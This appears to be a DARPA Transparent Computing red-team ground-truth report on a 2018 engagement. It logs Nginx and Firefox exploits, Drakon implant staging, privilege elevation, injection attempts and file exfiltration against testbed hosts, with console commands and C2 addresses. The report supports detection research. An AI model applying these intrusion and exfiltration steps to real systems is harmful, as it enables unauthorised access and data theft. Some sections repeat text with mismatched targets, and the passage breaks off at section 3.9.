## DARPA Transparent Computing

## TA5.1 Ground Truth Report Engagement 3

## Kudu Dynamics

May-2018

The views, opinions and/or findings expressed are those of the author and should not be interpreted as representing the official views or policies of the Department of Defense or the U.S. Government.

## Contents

1 Overview ….. 1
2 Attackers ….. 1
2.1 Nation State ….. 1
2.2 Common Threat ….. 1
2.3 Metasploit ….. 2
3 Nation State ….. 2
3.1 201804061100 CADETS - Nginx Backdoor w/ Drakon In-Memory ….. 3
3.2 201804101000 TRACE - Firefox Backdoor w/ Drakon In-Memory ….. 5
3.3201804101400 THEIA - Firefox Backdoor w/ Drakon In-Memory ….. 7
3.4 201804111000 FiveDirections - Firefox Backdoor w/ Drakon In-Memory ….. 10
3.5201804111000 TA5.2 - Firefox Backdoor w/ Drakon In-Memory ….. 12
3.620180411 1400 ClearScope - Firefox Backdoor w/ Drakon In-Memory ….. 13
3.720180412 ClearScope - Firefox Backdoor w/ Drakon In-Memory (Cont.) ….. 15
3.8 201804111500 CADETS - Nginx Backdoor w/ Drakon In-Memory ….. 16
3.9201804121000 TA5.2 - Browser Extension w/ Drakon Dropper ….. 18
3.10 201804121100 FiveDirections - Browser Extension w/ Drakon Dropper ….. 19
3.11 20180412 THEIA - Browser Extension w/ Drakon Dropper ….. 20
3.12 201804121300 TRACE - Browser Extension w/ Drakon Dropper ….. 22
3.13 201804121400 CADETS - Nginx Backdoor w/ Drakon In-Memory ….. 23
3.14 20180413 CADETS - Nginx Backdoor w/ Drakon In-Memory ….. 26
3.1520180413 1200 TRACE - Pine Backdoor w/ Drakon Dropper ….. 28
4 Common Threat ….. 30
4.1 201804061500 CADETS - E-mail Server ….. 30
4.2 201804061500 ClearScope - Phishing E-mail Link ….. 32
4.3201804091400 TA5.2 - Phishing E-mail Link ….. 33
4.4201804091500 FiveDirections - Phishing E-mail w/ Excel Macro ….. 34
4.5201804101200 TRACE - Phishing E-mail Link ….. 36
4.6 201804101300 THEIA - Phishing E-mail w/ Link ….. 37
4.7 201804101400 TA5.2 Windows - Phishing E-mail w/ Link ….. 38
4.8201804131400 THEIA - Phishing E-mail w/ Executable Attachment ….. 39
4.9201804131400 TRACE - Phishing E-mail w/ Executable Attachment ….. 40
4.10201804131500 FiveDirections - Phishing E-mail w/ Executable ….. 42
4.11 20180413 TA5.2 Windows ….. 42
5 Metasploit ….. 43
5.1 20180413 ClearScope ….. 43

## 1 Overview

The purpose of this document is to detail the events which occurred during the third Transparent Computing (TC) adversarial engagement. These engagement details include information on the data set generation technologies, a description of the scenarios, a list of the tools used, information about each attack, an evaluation of each analysis report, some sample attack graphs, and some sample attack logs. All of the attack graphs and the TA2 analysis reports accompany this report.

The third engagement consisted of 1 scenario with multiple independent attackers, described in Section
2. The attacks are described in Section 3.

## 2 Attackers

The attackers consisted of two main groups, a nation state and a common threat. A few one off attacks were performed by a third group exclusively using Metasploit tools.

### 2.1 Nation State

The goal of the nation state attacker was to steal proprietary and personal information from the targeted company. First, the attacker intended to exploit the webserver hosted on FreeBSD, inject into the SSHD process, and then wait. At this point, the attacker would monitor connections and network activity while residing on the FreeBSD host. Next, the attacker would target and exploit the discovered hosts to exfil proprietary data. Finally, the attacker would discover the phone, exploit it, and exfil any PII available. The nation state attacker would accomplish these goals using the Nginx backdoor, the Firefox backdoor, the browser extension, Drakon APT, micro APT. Additionally, capabilities include HTTP comms, ability to create a new elevated process, and ability to inject a .dll or .so into a process. The following table lists of the tools available for each TA1 performer.

|  | Nginx Backdoor | Firefox Backdoor | Password Manager | Loader Drakon APT | HTTP Comms | Port Scan | Elevate Process | Process Injection |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| CADETS | X |  |  | X | X | X | X | X |
| ClearScope |  | X |  | X | X |  | X | X |
| FAROS |  | X | X | X | X |  |  |  |
| FiveDirections |  | X | X | X | X |  |  |  |
| THEIA |  | X | X | X | X | X | X | X |
| TRACE |  | X | X | X | X | X | X | X |
| TA5.2 |  | X | X | X | X |  |  |  |

### 2.2 Common Threat

The goal of the common threat attacker was to steal PII data for financial gain by deceiving the targeted users into providing access to the target network. First, the attacker intended to spear phish a known email address, bob@bovia.com, by impersonating the Bovia company. The attacker would then use stolen credentials to access the user’s account. From this point, the attacker could impersonate the victim to phish other targets found in the victim’s contact list. The attacker would continue doing this
until it gained access to as many targets as possible, collecting any and all PII encountered along the way. The common threat attacker would accomplish these goals using phishing e-mails, powershell scripts, a malicious Excel spreadsheet macro, a Pine backdoor, and a malware executable. The following table lists of the tools available for each TA1 performer.

|  | Phishing Email Link | Phishing Email Attachment | Excel Macro | Powershell Script | Pine Backdoor | New Malware |
| --- | --- | --- | --- | --- | --- | --- |
| CADETS |  |  |  |  |  |  |
| ClearScope | X |  |  |  |  |  |
| FAROS |  | X | X | X |  | X |
| FiveDirections |  | X | X | X |  | X |
| THEIA | X | X |  |  |  | X |
| TRACE | X | X |  |  | X | X |
| TA5.2 | X | X | X | X |  | X |

### 2.3 Metasploit

A few one off attacks were used against ClearScope and TA5.2 using Metasploit capabilities. The attacker tried and failed to use EternalBlue against TA5.2 because the Windows target was patched, preventing the SMB exploit. The attacks against ClearScope also did not work as expected using an infected APK, but it is not yet clear why they failed.

## 3 Nation State

This section consists of details on the Nation State attacks. They are listed in the following table.

| Date | Time | Target | Tool | Description |  |
| --- | --- | --- | --- | --- | --- |
| 2018-04-06 | 1100 | CADETS | Drakon | Nginx backdoor with drakon APT in memory |  |
| 2018-04-10 | 1000 | TRACE | Drakon | Firefox backdoor with drakon APT in memory |  |
| 2018-04-10 | 1400 | THEIA | Drakon | Firefox backdoor with drakon APT in memory |  |
| 2018-04-11 | 1000 | FiveDirections | Drakon | Firefox backdoor with drakon APT in memory |  |
| 2018-04-11 | 1000 | TA5.2 | Drakon | Firefox backdoor with drakon APT in memory |  |
| 2018-04-11 | 1100 | FAROS | Drakon | N/A |  |
| 2018-04-11 | 1400 | ClearScope | Drakon | Firefox backdoor with drakon APT in memory |  |
| 2018-04-11 | 1500 | CADETS | Drakon | Nginx backdoor with drakon APT in memory |  |
| 2018-04-12 | 1000 | TA5.2 | Drakon | Browser extension with drakon APT on disk |  |
| 2018-04-12 | 1100 | FiveDirections | Drakon | Browser extension with drakon APT on disk |  |
| 2018-04-12 | 1200 | THEIA | Drakon | Browser extension with drakon APT on disk |  |
| 2018-04-12 | 1300 | TRACE | Drakon | Browser extension with drakon APT on disk |  |
| 2018-04-12 | 1400 | CADETS | Drakon | Nginx backdoor with drakon APT in memory |  |
| 2018-04-13 | 0900 | CADETS | Drakon | Nginx backdoor with drakon APT in memory |  |
| 2018-04-13 | 1200 | TRACE | Drakon | Browser extension with drakon APT on disk |  |

### 3.1201804061100 CADETS - Nginx Backdoor w/ Drakon In-Memory

Began attack with CADETS FreeBSD by exploiting Nginx. The first attempt to exploit Nginx failed. The second attempt succeeded and resulted in loaderDrakon connected to an operator console shell. The attacker downloaded a file to be elevated as a new process running as root. The elevated process downloaded and ran the netrecon module. The netrecon module failed to connect out to the first netcat address, 154.145.113.18:80. The second attempt worked with netcat address 61.167.39.128:80. The attacker downloaded the libdrakon module to be injected to location /var/log/devc. The attacker tried to inject into sshd PID 809 but the injection failed. The CADETS host locked up around this time and resulted in a kernel panic. This resulted in lost connection to loaderDrakon on the target. Do not know what caused the kernel panic but CADETS was going to investigate.

### 3.1.1 Comments

The first attack on the target network was the FreeBSD server. The plan was to gain access to CADETS, inject into a process like sshd, and sit there for a week while performing recon on the other networked hosts.

Unfortunately, we ran into too many problems preventing us from being able to do so. We discovered during the attack that our process injection was not working. Process injection requires our elevate driver, which must be built using the kernel headers on the target in order for it to work properly, but we had gotten the correct kernel headers from CADETS and tested previously during the setup week without issue. We do not know what changed or why it no longer worked. We did find a problem with our elevate driver not releasing a mutex in some cases. It’s possible this condition was occurring on the CADETS host after benign activity had been running or while the TA1 technology is running. This lead us to the realization that testing on the target environment alone is not enough. We need to start testing on the target environment with the benign activity running and the TA1 technology recording and publishing for the next engagement. As a result of our failed process injection, CADETS itself had a kernel panic, and we lost access to the target. We would go on to retry process injection a few more times over the engagement period without success.

### 3.1.2 Event Log

- 11:21 HTTP post sent, exploit worked but no drakon connection to operator console
- 11.22 Successful, connect back
- 11:33 elevate
- 11:38 nrinfo
- 11:39 nrtcp 154.145.113.18 80
- 11:42 nrtcp 61.167.39.128 80
- 12:04 putfile ./deploy/archive/libdrakon.freebsd.x64.so_152.111.159.139 /var/log/devc
- 12:04 ps
- 12:08 inject foo 123
- 12:08 inject/var/log/devc xxx
- CADETS crashed, lost shell, no injection

### 3.1.3 Addresses

- [eth0:800] 81.49.200.166:80 -> 128.55.12.167:8000 http_post
- [eth0:801] 78.205.235.65:80 -> 128.55.12.167:8001 shellcode_server
- [eth0:802] 200.36.109.214:80 -> 128.55.12.167:8002 loaderDrakon.freebsd.x64
- [eth0:803] 139.123.0.113:80 -> 128.55.12.167:8003 drakon.freebsd.x64
- [eth0:804] 152.111.159.139:80 -> 128.55.12.167:8004 libdrakon.freebsd.x64.so
- [eth0:805] 154.143.113.18:80 -> 128.55.12.167:8005 netrecon (nrtcp fail)
- [eth0:806] 61.167.39.128:80 -> 128.55.12.167:8006 netrecon (nrtcp success)

### 3.1.4 Interactions

### 3.1.4.1 Files

- F1>putfile ./deploy/archive/drakon.freebsd.x64_139.123.0.113 /tmp/vUgefal
- F2>putfile ./deploy/archive/libdrakon.freebsd.x64.so_152.111.159.139 /var/log/devc
- F2>inject /var/log/devc 809

### 3.1.4.2 Processes

- F1>elevate /tmp/vUgefal

### 3.1.4.3 Connections

- exploit: connection on port 80 from 81.49.200.166
- nginx: connection to 78.205.235.65:80
- nginx: connection to 200.36.109.214:80
- vUgefal: connection to 139.123.0.113:80
- F2>nrtcp 154.145.113.18 80 (failed?)
- F2>nrtcp 61.167.39.128 80

### 3.1.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-08_1142_1428_313_259.jpg)

### 3.2201804101000 TRACE - Firefox Backdoor w/ Drakon In-Memory

Began attack with TRACE Ubuntu $14.04 \times 64$ by exploiting Firefox 54.0.1 using a malicious ad server via the www.allstate.com website. The exploit resulted in the drakon implant running in memory in the Firefox process with a connection out to the attacker operator console. The attacker used putfile to write a drakon implant executable binary to the target host’s disk. The attacker then executed the drakon implant from the target disk using a privilege escalated execution capability to run the new process as root. The new root drakon implant process connected out to the operator console to give the attacker a 2nd shell to the target host, this time with root access. The attacker closed the non-root shells and switched over to the root shell. The attacker then wrote another file to disk to be used later and left the connection to the operator console open. Unfortunately, the operator console crashed not long after, and the connection was unintentionally lost.

### 3.2.1 Comments

Our second target was the Linux development computers. Had we been able to persist on the CADETS host, we would have performed some network recon to discover the THEIA and TRACE hosts. In this case, since that did not happen, we instead used an advertisement server to host a malicious advertisement. In this case, the exploit was sent via an ad on the www.allstate.com website. The goal

## UNCLASSIFIED

of the attack was to drop a malicious payload to disk which would be triggered later during the engagement period via a different access method.

We encountered several problems during the attack. The first exploit attempt resulted in Firefox crashing. The second attempt resulted in Firefox crashing and the TRACE host locking up for while, which resulted in a huge spike of activity in TRACE’s publishing. The spike was large enough that the TRACE team noticed and contacted BBN about accessing the host to check logs. It was later determined from the logs that TRACE had dropped some records during the spike but ultimately recovered. While waiting for the system to recover, we moved on to target THEIA. As the THEIA host was also experiencing performance issues, we returned half an hour later and tried again. For some reason, the Firefox exploit failed a few more times and crashed Firefox before eventually working and resulting in a shell.

### 3.2.2 Event Log

- 09:46 TRACE www.allstate.com script connect but fail firefox crash
- 09:48 TRACE Firefox opened to www.allstate.com and fail, system locked up
- 10:22 TRACE www.allstate.com
- 10:26 TRACE www.allstate.com
- 10:30 TRACE www.allstate.com crash?
- 10:31 TRACE www.allstate.com
- 10:40 TRACE www.allstate.com
- OC2 2.233.33.53 (multiple failed connection attempts)
- 10:49 TRACE www.allstate.com
- 10:49 Received 2 connections to the OC2
- 10:51 elevate drakon
- 10:53 quit L1
- 10:53 quit L2
- 11:09 putfile ./deploy/archive/libdrakon.linux.x64.so_5.214.163.155 /var/log/xtmp
- Left L3 connection open
- Lost L3 connection when OC2 crashed

### 3.2.3 Addresses

- [eth0:890] 145.199.103.57:80 -> 128.55.12.167:8010 TRACE webserver
- [eth0:891] 61.130.69.232:80 -> 128.55.12.167:8011 TRACE shellcode_server
- [eth0:892] 2.233.33.52:80 -> 128.55.12.167:8012 TRACE loaderDrakon.linux.x64
- [eth0:893] 180.156.107.146:80 -> 128.55.12.167:8013 TRACE drakon.linux.x64
- [eth0:894] 5.214.163.155:80 -> 128.55.12.167:8014 TRACE libdrakon.linux.x64.so

### 3.2.4 Interactions

### 3.2.4.1 Files

- L1>putfile ./deploy/archive/drakon.linux.x64_180.156.107.146 /home/admin/cache
- L3>putfile ./deploy/archive/libdrakon.linux.x64.so_5.214.163.155 xtmp

### 3.2.4.2 Processes

- L1>elevate/home/admin/cache

### 3.2.4.3 Connections

- exploit: www.allstate.com 145.199.103.57:80
- firefox: connection to 61.130.69.232:80
- firefox: connection to 2.233.33.53:80
- cache: connection to 180.156 .107 .146

### 3.2.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-10_1408_1140_728_257.jpg)

### 3.3201804101400 THEIA - Firefox Backdoor w/ Drakon In-Memory

Began attack with THEIA Ubuntu $12.04 \times 64$ by exploiting Firefox 54.0.1 using a malicious ad server via the www.gatech.edu website. The exploit resulted in the drakon implant running in memory in the Firefox process with a connection out to the attacker operator console. The attacker used putfile to write a drakon implant executable binary to the target host’s disk. The attacker then executed the
drakon implant from the target disk using a privilege escalated execution capability to run the new process as root. The new root drakon implant process connected out to the operator console to give the attacker a 2nd shell to the target host, this time with root access. The attacker closed the non-root shell and switched over to the root shell. At this point the drakon implant stopped responding, and we lost connection to the THEIA host (as well as the open connection to the TRACE host from earlier today). The attacker gained access once again when Firefox browsed to www.gatech.edu. The attacker then wrote another file to disk to be used later and left the connection to the operator console open.

### 3.3.1 Comments

Our second target was the Linux development computers. Had we been able to persist on the CADETS host, we would have performed some network recon to discover the THEIA and TRACE hosts. In this case, since that did not happen, we instead used an advertisement server to host a malicious advertisement. In this case, the exploit was sent via an ad on the www.allstate.com website. The goal of the attack was to drop a malicious payload to disk which would be triggered later during the engagement period via a different access method.

When we first tried to run the attack against the THEIA host, we found that benign activity had been failing to connect via SSH or VNC because the THEIA host had been locked up and unresponsive for some unknown amount of time. The TA2 performers and BBN realized that THEIA’s publishing had falled behind and was publishing old data, which is why no one had detected that the THEIA host was unresponsive. BBN rebooted the THEIA host for us, and we re-setup it up. We waited a few more hours and tried attacking again in the afternoon. Similar to TRACE, Firefox 54.0.1 crashed a few times before the exploit finally worked. Firefox also locked up the system and had to be killed via an SSH connection before the exploit eventually worked. This did not happen during testing, but there appears to be some conflict or issue between the Firefox 54.0.1 backdoor and the BBN range with benign activity and TA1 performer technologies running. Additional testing is required to figure this out.

### 3.3.2 Event Log

- 09:58 THEIA is unreachable, going to restart
- 13:41 www.allstate.com crash
- 13:41 www.allstate.com crash
- 13:41 www.allstate.com crash
- 13:41 Failed 3/4 times, firefox crashed, system locked up
- admin@ta1-theia-target:~$ ps -aux | grep firefox
- admin@ta1-theia-target:~$ sudo kill -95771
- 14:31 www.gatech.edu
- 14:31 Shell from THEIA
- 14:35 putfile clean
- 14:35 elevate clean
- 14:35 quit
- 14:35 connect back
- 14:51 drakon (clean as root) stopped responding
- 14:51 lost connection to TRACE when OC crashed

## UNCLASSIFIED

- 14:55 re-exploit gatech.edu
- 14:55 putfile profile
- putfile /var/log/xdev
- Left connection L5 in OC2 open

### 3.3.3 Addresses

- [eth0:890] 145.199.103.57:80 -> 128.55.12.167:8010 webserver (www.allstate.com)
- [eth0:891] 61.130.69.232:80 -> 128.55.12.167:8011 shellcode_server (www.allstate.com)
- [eth0:894] 5.214.163.155:80 -> 128.55.12.167:8014 libdrakon.linux.x64.so
- [eth0:896] 161.116.88.72:80 -> 128.55.12.167:8016 drakon.linux.x64
- [eth0:897] 146.153.68.151:80 -> 128.55.12.167:8017 loaderDrakon.linux.x64
- [eth0:898] 104.228.117.212:80 -> 128.55.12.167:8018 webserver (www.gatech.edu)
- [eth0:899] 141.43.176.203:80 -> 128.55.12.167:8019 shellcode_server (www.gatech.edu)
- [eth0:908] 7.149.198.40:80 -> 128.55.12.167:8028 netrecon (www.gatech.edu)

### 3.3.4 Interactions

### 3.3.4.1 Files

- L4>putfile ./deploy/archive/drakon.linux.x64_161.116.88.72 clean
- L4>rm clean
- L1>putfile ./deploy/archive/drakon.linux.x64_161.116.88.72 /home/admin/profile
- rm profile
- L2>putfile ./deploy/archive/libdrakon.linux.x64.so_5.214.163.155 xdev

### 3.3.4.2 Processes

- L4>elevate/home/admin/clean
- L1>elevate/home/admin/profile

### 3.3.4.3 Connections

- exploit: www.allstate.com 145.199.103.57:80
- firefox: connection to 61.130.69.232:80 (firefox crash?)
- exploit: www.gatech.edu 104.228.117.212:80
- firefox: connection to 141.43.176.203:80
- firefox: connection to 146.153.68.151:80
- profile: connection to 161.116.88.72:80
- L2>nrtcp 7.149.198.40 80

### 3.3.5 Graph

## UNCLASSIFIED

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-13_1253_1606_266_259.jpg)

### 3.4201804111000 FiveDirections - Firefox Backdoor w/ Drakon In-Memory

Began attack with FiveDirections Windows 10 by exploiting Firefox 54.0.1 by browsing to www.cnpc.com.cn. Via the exploit, drakon was loaded into memory in the Firefox process, which connected out to the operator console for C 2 . The attacker loaded the netrecon module to recon the network interfaces of the target host. The attacker exfil’ed multiple files from the target host’s documents directory. The attacker intended to leave the connection open for later but lost access when the netrecon UDP exfil failed.

### 3.4.1 Comments

The final targets were the Windows hosts. The goal of the attack was to exfil sensitive information, including documents, contacts, passwords, etc.

Similar to the Linux targets, Firefox 54.0.1 crashed on Windows multiple times before the exploit worked. Further testing is required to root cause this issue and determine if it is a side effect of activity, TA1 performer conflict, or the backdoor port itself to this version of Firefox. We eventually gained access to FiveDirections but had limited capabilites on Windows versus the other operating systems. We did not have the elevate driver or process injection ready for engagement 3 and therefore could not
use them on FiveDirections. We deployed the netrecon module, exfil’ed its output, and exfil’ed multiple files from the target.

### 3.4.2 Event Log

- 1000 Browsed Firefox to www.cnpc.com.cn using shellcode_server 1
- 1000 Firefox crash
- 1001 Firefox crash
- 1003 Firefox crash
- 1007 Browsed Firefox to www.cnpc.com.cn using shellcode_server 2
- 1007 Firefox crash
- 1009 Firefox connect
- 1015 netrecon exfil 193.189.212.26:80
- 1039 hostname
- 1040 nrudp 27.56.56.211 80
- 1040 no response, firefox crash

### 3.4.3 Addresses

- [eth0:900] 179.252.65.246:80 -> 128.55.12.167:8020 webserver
- [eth0:902] 16.54.116.146:80 -> 128.55.12.167:8022 loaderDrakon
- [eth0:905] 156.78.147.114:80 -> 128.55.12.167:8025 shellcode_server
- [eth0:906] 193.189.212.26:80 -> 128.55.12.167:8026 netrecon tcp
- [eth0:907] 27.56.56.211:80 -> 128.55.12.167:8027 netrecon udp

### 3.4.4 Interactions

### 3.4.4.1 Files

- W1>cat trains.rtf
- W1>cat malicious.rtf
- W1>cat locomotives.rtf
- W1>cat locomotives.rtf
- W1>cat Document.rtf
- W1>cat MissleAlert.rtf
- W1>getfile Missledefence.doc
- W1>getfile trains.docx
- W1>getfile test.docx
- W1>getfile Covert.xlsx
- W1>cat hosts

### 3.4.4.2 Connections

- exploit www.cnpc.com.cn 179.252.65.246:80
- firefox: connection to 156.78 .147.114:80
- firefox: connection to $16.54 .116 .146: 80$
- W1>nrtcp 193.189.212.26 80
    
    ![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-15_598_1630_249_242.jpg)
    

### 3.5201804111000 TA5.2 - Firefox Backdoor w/ Drakon In-Memory

Began attack with FiveDirections Windows 10 by exploiting Firefox 54.0.1 by browsing to www.cnpc.com.cn. Via the exploit, drakon was loaded into memory in the Firefox process, which connected out to the operator console for C 2 . The attacker loaded the netrecon module to recon the network interfaces of the target host. The attacker exfil’ed multiple files from the target host’s documents directory. The attacker intended to leave the connection open for later but lost access when the OC2 crashed.

### 3.5.1 Comments

The final targets were the Windows hosts. The goal of the attack was to exfil sensitive information, including documents, contacts, passwords, etc.

When we first tried to attack the host, we found that Firefox had crashed and was not responding, presumably from benign activity as this was before the attack. Once we began the attack, though, similar to the Linux targets, Firefox 54.0.1 crashed on Windows before the exploit worked; however, it took fewer tries and seemed more stable than on FiveDirections. Further testing is required to root cause this issue and determine if it is a side effect of activity, TA1 performer conflict, or the backdoor port itself to this version of Firefox. We eventually gained access to FiveDirections but had limited capabilites on Windows versus the other operating systems. We did not have the elevate driver or process injection ready for engagement 3 and therefore could not use them on FiveDirections. We deployed the netrecon module, exfil’ed its output, and exfil’ed multiple files from the target.

### 3.5.2 Event Log

- 1043 Checked host, Firefox had crashed and was not responding
- 1047 crash
- 1049 www.cnpc.com.cn 156.78.147.114
- 1050 nrtcp netrecon 1
- 1054 nrtcp netrecon 2
- left open connection
- crashed

### 3.5.3 Addresses

- [eth0:900] 179.252.65.246:80 -> 128.55.12.167:8020 webserver
- [eth0:901] 198.148.89.255:80 -> 128.55.12.167:8021 shellcode_server 1
- [eth0:902] 16.54.116.146:80 -> 128.55.12.167:8022 loaderDrakon
- [eth0:905] 156.78.147.114:80 -> 128.55.12.167:8025 shellcode_server 2
- [eth0:906] 193.189.212.26:80 -> 128.55.12.167:8026 netrecon 1
- [eth0:907] 27.56.56.211:80 -> 128.55.12.167:8027 netrecon 2

### 3.5.4 Interactions

### 3.5.4.1 Files

- W1>cat Happy_hunting.rtf
- W1>cat Freight_info.rtf
- W1>cat Document.rtf
- W1>getfile Targeting_system.rtf
- W1>getfile Missledefence.doc
- W1>getfile Covert.xlsx
- W1>cat hosts
- W1>cat networks
- W1>cat services

### 3.5.4.2 Connections

- W1>nrtcp 193.189.212.26 80
- W1>nrtcp 27.56.56.211 80

### 3.6201804111400 ClearScope - Firefox Backdoor w/ Drakon In-Memory

Began the attack with ClearScope Android 6.0.1 exploit of Firefox 54.0.1 by browsing to www.mit.gov.jo. The first attempt worked; however, the browser was closed by benign activity before the attacker had a chance to pivot from the Firefox process to a new process. The exploit was repeated by once again browsing to www.mit.gov.jo, and this time the attacker was able to remain on the system when Firefox was closed. The attacker downloaded a libdrakon implant .so to the target file system and then elevated it to run a new instance of the drakon implant as a root process. Unfortunately, module loading in general failed on ClearScope, including the ability to inject drakon into a process. The connection to the operator console was left open.

### 3.6.1 Comments

The Firefox 54.0.1 worked multiple times. We had problems with module loading on ClearScope, which we have not seen before. We were unable to run the netrecon module or the inject module, both of which were tested during the setup period. It’s possible that there was something bad about that particular attack instance, but it’s also possible that it’s something about the environment during that particular run. Was it a conflict with ClearScope? Was SELinux unexpectedly running? We’re not sure at this point and additional testing is required after the engagement.

### 3.6.2 Event Log

- 1355 Browsed Firefox to www.mit.gov.jo, success with connection A1

## UNCLASSIFIED

- 1400 failed to write to target disk
- 1403 lost connection
- /data/data/org.mozilla.fennec_firefox_dev/
- /data/local/tmp
- 1415 shell A2
- 1416 lost connection
- 1419 try again
- 1420 shell A3
- 1422 elevate /data/data/org.mozilla.fennec_firefox_dev/shared_files
- 1422 shell A4
- 1422 rm shared_files
- 1426 failed to run netrecon
- 1445 putfile csb.tracee.27331.27355
- 4241 root (installd)
- 1447 Inject failed
- /data/data/org.mozilla.fennec_firefox_dev/csb.tracee.27331.27355
- OC2 A4 connection left open

### 3.6.3 Addresses

- [eth0:910] 153.178.46.202:80 -> 128.55.12.167:8030 webserver
- [eth0:912] 111.82.111.27:80 -> 128.55.12.167:8032 shellcode_server
- [eth0:913] 166.199.230.185:80 -> 128.55.12.167:8033 loaderDrakon
- [eth0:914] 188.167.106.122:80 -> 128.55.12.167:8034 libdrakon (failed)
- [eth0:915] 140.57.183.17:80 -> 128.55.12.167:8035 drakon
- [eth0:916] 193.72.18.131:80 -> 128.55.12.167:8036 netrecon (failed)

### 3.6.4 Interactions

### 3.6.4.1 Files

- A3>putfile ./deploy/archive/drakon.android.arm32_140.57.183.17 shared_files
- A4>cat hosts
- A4>getfile fb-schedule
- A4>putfile ./deploy/archive/libdrakon.android.arm32.so_188.167.106.122 csb.tracee.27331.27355

### 3.6.4.2 Processes

- A3>elevate / data/data/org.mozilla.fennec_firefox_dev/shared_files
- A4>inject /data/data/org.mozilla.fennec_firefox_dev/csb.tracee.27331.27355 424 (failed)

### 3.6.4.3 Connections

- exploit: www.mit.gov.jo 153.178.46.202:80
- firefox: connection to 111.82.111.27:80
- firefox: connection to $166.199 .230 .185: 80$
- shared_files: connection to 140.57.183.17:80

## UNCLASSIFIED

### 3.6.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-18_804_1608_309_257.jpg)

### 3.720180412 ClearScope - Firefox Backdoor w/ Drakon In-Memory (Cont.)

Continued the attack against ClearScope by using connection A4 left open in the operator console from the previous attack. The connection was to a new drakon process with root privileges which was created by the attacker. The attacker downloaded the libdrakon.so implant module to the target disk and tried to inject it into the sshd process. Since the process injection failed, the attacker downloaded and elevated new drakon implant process with a new connection (A5) to the operator console. The attacker tried to repeat the process injection but this time as root. The attacker downloaded the libdrakon.so module and tried to inject it into sshd once again. The process injection failed again. The attacker left the connections to the operator console open.

### 3.7.1 Comments

Similar to other attacks, we encountered several problems while carrying out the ClearScope attacks. Once again, we were still unable to run modules on target on Android, including both netrecon and inject modules. These modules were tested during the setup week and were expected to work during the engagement. There were a couple of reboots between the setup week and the engagement, did something change in that time? Or was the issue something with the current session of the operator console? We could not restart the operator console without losing existing connections, so we did not try this step during the engagement. Once again, we understand we need more testing time with on the BBN range with the TA1 performers technologies moving forward.

### 3.7.2 Event Log

- 1519 Used existing, open connection
- 1519 whoami
- 1519 putfile /data/data/firefox.. /libs
- 15194241 root (installd)
- 1521 inject 424 failed
- 1524 put shared_lib
- 1524 elevate worked (L5)
- putfile tmp18d17sn1
- connection L4 and L5 left open

### 3.7.3 Addresses

- [eth0:910] 153.178.46.202:80 -> 128.55.12.167:8030 webserver (used days ago in orginal attack)
- [eth0:912] 111.82.111.27:80 -> 128.55.12.167:8032 shellcode_server (used days ago in original attack)
- [eth0:913] 166.199.230.185:80 -> 128.55.12.167:8033 loaderDrakon (connection left open from original attack)
- [eth0:914] 188.167.106.122:80 -> 128.55.12.167:8034 libdrakon (failed)
- [eth0:915] 140.57.183.17:80 -> 128.55.12.167:8035 drakon
- [eth0:916] 193.72.18.131:80 -> 128.55.12.167:8036 netrecon (failed)

### 3.7.4 Interactions

### 3.7.4.1 Files

- A4>putfile ./deploy/archive/libdrakon.android.arm32.so_188.167.106.122 libs
- A4>rm lib
- A4>putfile ./deploy/archive/drakon.android.arm32_140.57.183.17 shared_lib
- A5>putfile ./deploy/archive/libdrakon.android.arm32.so_188.167.106.122 tmp18d17sn1
- A5>rm tmp18d17sn1

### 3.7.4.2 Processes

- A4>inject/data/data/org.mozilla.fennec_firefox_dev/lib 424 (failed)
- A4>elevate / data/data/org.mozilla.fennec_firefox_dev/shared_lib

### 3.7.4.3 Connections

- shared_lib: connection to 140.57.183.17

### 3.8201804111500 CADETS - Nginx Backdoor w/ Drakon In-Memory

The attacker continued the attack against CADETS by once again exploiting Nginx with a malformed HTTP request. This time, the exploit worked on the first attempt, resulting in a drakon implant running in memory of Nginx with a shell connected via HTTP to the operator console. The attacker downloaded the libdrakon implant .so to be injected into the sshd process. The attacker tried process injection but once again failed, resulting in a CADETS crash.

### 3.8.1 Comments

The original attack on Friday $4 / 6$ was meant to persist with an open connection. When CADETS crashed during our attack, our connection to the target host was lost. Process injection with the drakon implant failed at the time, so we retried the attack to give process injection another chance to succeed. Unfornately, injection failed once again, and the CADETS host was crashed, requiring another reboot.

## UNCLASSIFIED

### 3.8.2 Event Log

- 15:08 throw http payload
- 15:10 putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 sendmail (failed)
- 15:11 rm vUGefai (failed)
- 15:12 putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 grain
- 15:15 inject /tmp/grain 802
- 15:15 cadets crashed

### 3.8.3 Addresses

- [eth0:920] 25.159.96.207:80 -> 128.55.12.167:8040 http post
- [eth0:921] 76.56.184.25:80 -> 128.55.12.167:8041 shellcode_server
- [eth0:922] 155.162.39.48:80 -> 128.55.12.167:8042 loaderDrakon
- [eth0:923] 198.115.236.119:80 -> 128.55.12.167:8043 libdrakon (failed)

### 3.8.4 Interactions

### 3.8.4.1 Files

- F1>putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 sendmail (failed)
- F1>rm vUGefai (failed)
- F1>putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 grain

### 3.8.4.2 Processes

- F1>inject /tmp/grain 802 (failed and caused kernel panic)

### 3.8.4.3 Connections

- exploit: connection on port 80 from 25.159.96.207
- nginx: connection to 76.56.184.25
- nginx: connection to $155.162 .39 .48: 80$

### 3.8.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-20_674_1582_1746_266.jpg)

### 3.9201804121000 TA5.2 - Browser Extension w/ Drakon Dropper

Continued attack against TA5.2-windows by trying to exploit the target via the malicious pass manager browser extension in Firefox 54.0.1. The attacker tried to load drakon into the memory of the browser extension, but this was unsuccessful. So, the attacker resorted to writing the drakon implant executable to disk on the target upon exploiting the browser extension. Drakon failed to run from disk, and the file was left on disk after the failed attack.

### 3.9.1 Comments

